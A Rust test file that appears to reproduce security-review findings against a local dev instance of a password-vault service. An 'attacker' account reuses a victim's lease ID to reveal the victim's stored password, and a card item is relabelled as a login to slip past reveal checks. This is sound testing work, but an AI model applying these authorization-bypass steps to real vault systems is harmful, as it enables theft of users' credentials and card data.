//! Live checks against the running dev node (127.0.0.1:8790), signed with the dev caller key and dev capabilities.
//! Run with --ignored.
use std::io::{Read, Write};
use serde_json::{json, Value};
use cave_core::b64;
use cave_core::testing::{default_policy, Device};

const URL: &str = "127.0.0.1:8790";

fn post(method: &str, body: &Value) -> (u16, Value) {
    let mut s = std::net::TcpStream::connect(URL).unwrap();
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_millis() as u64;
    let payload = cave_core::testing::with_capability(method, body.clone(), now).to_string();
    let signed: String = cave_core::auth::sign_call(&cave_core::auth::dev::caller_for(method), method, payload.as_bytes(), now, &cave_core::keys::random::<16>())
        .pairs()
        .into_iter()
        .map(|(n, v)| format!("{n}: {v}\r\n"))
        .collect();
    write!(s, "POST /v1/{method} HTTP/1.1\r\nHost: {URL}\r\nContent-Type: application/json\r\n{signed}Content-Length: {}\r\nConnection: close\r\n\r\n{payload}", payload.len()).unwrap();
    let mut out = String::new();
    s.read_to_string(&mut out).unwrap();
    let (head, body) = out.split_once("\r\n\r\n").unwrap();
    let status: u16 = head.split_whitespace().nth(1).unwrap().parse().unwrap();
    (status, serde_json::from_str(body.trim()).unwrap_or(Value::Null))
}
fn ch(user: &str) -> Value {
    post("challenge", &json!({"userId": user, "deviceNonce": b64::encode(cave_core::keys::random::<16>())})).1["challenge"].clone()
}
fn setup(dev: &Device, user: &str, lease_id: &str) {
    let c = ch(user);
    assert_eq!(post("pin", &json!({"userId": user, "pin": dev.pin(&c)})).0, 200);
    let c = ch(user);
    let not_after = c["at"].as_u64().unwrap() + 6 * 86_400_000;
    let (st, b) = post("grant", &json!({"userId": user, "lease": dev.lease(&c, lease_id, "chain", not_after, default_policy("personal-vault-1"))}));
    assert_eq!(st, 200, "{b}");
}

#[test]
#[ignore]
fn live_findings() {
    let tag = b64::encode(cave_core::keys::random::<6>()).replace('-', "x").replace('_', "y");
    let (victim_id, attacker_id) = (format!("review-victim-{tag}"), format!("review-operator-{tag}"));
    let lease_id = format!("lease-{tag}");
    let victim = Device::new(&victim_id, 11);
    let attacker = Device::new(&attacker_id, 12);
    setup(&victim, &victim_id, &lease_id);
    setup(&attacker, &attacker_id, &lease_id);
    // evict, re-cache victim, reveal as attacker
    let c = ch(&attacker_id);
    let dup = attacker.lease(&c, &lease_id, "chain", c["at"].as_u64().unwrap() + 86_400_000, default_policy("personal-vault-1"));
    println!("F1 evict grant: {:?}", post("grant", &json!({"userId": attacker_id, "lease": dup})));
    let payload = json!({"title": "Bank", "urls": [{"url": "https://example.com"}], "loginFields": [
        {"id": "p", "designation": "password", "fieldType": "password", "value": "victim-live-password"}], "sections": [], "passkeys": []});
    let (row, access) = victim.item("item-v", "personal-vault-1", "001", payload);
    println!("F1 overview(victim): {}", post("overview", &json!({"userId": victim_id, "rows": [{"itemRow": row, "accessRow": access}]})).0);
    println!("F1 reveal as {attacker_id}: {:?}", post("reveal", &json!({"userId": attacker_id, "itemRow": row, "accessRow": access,
        "field": "password", "origin": "https://example.com"})));
    // F4: card relabelled as login
    let card = json!({"title": "Visa", "urls": [], "loginFields": [], "sections": [{"id": "card", "fields": [{"id": "ccnum",
        "value": {"type": "creditCardNumber", "creditCardNumber": "4111111111111111"}}]}]});
    let (mut crow, caccess) = victim.item("card-v", "personal-vault-1", "002", card);
    let body = |r: &Value| json!({"userId": victim_id, "itemRow": r, "accessRow": caccess, "field": "card.ccnum", "origin": "https://x.example"});
    println!("F4 card as 002: {:?}", post("reveal", &body(&crow)));
    crow["metadata"]["category"] = json!("001");
    println!("F4 card relabelled 001: {:?}", post("reveal", &body(&crow)));
}
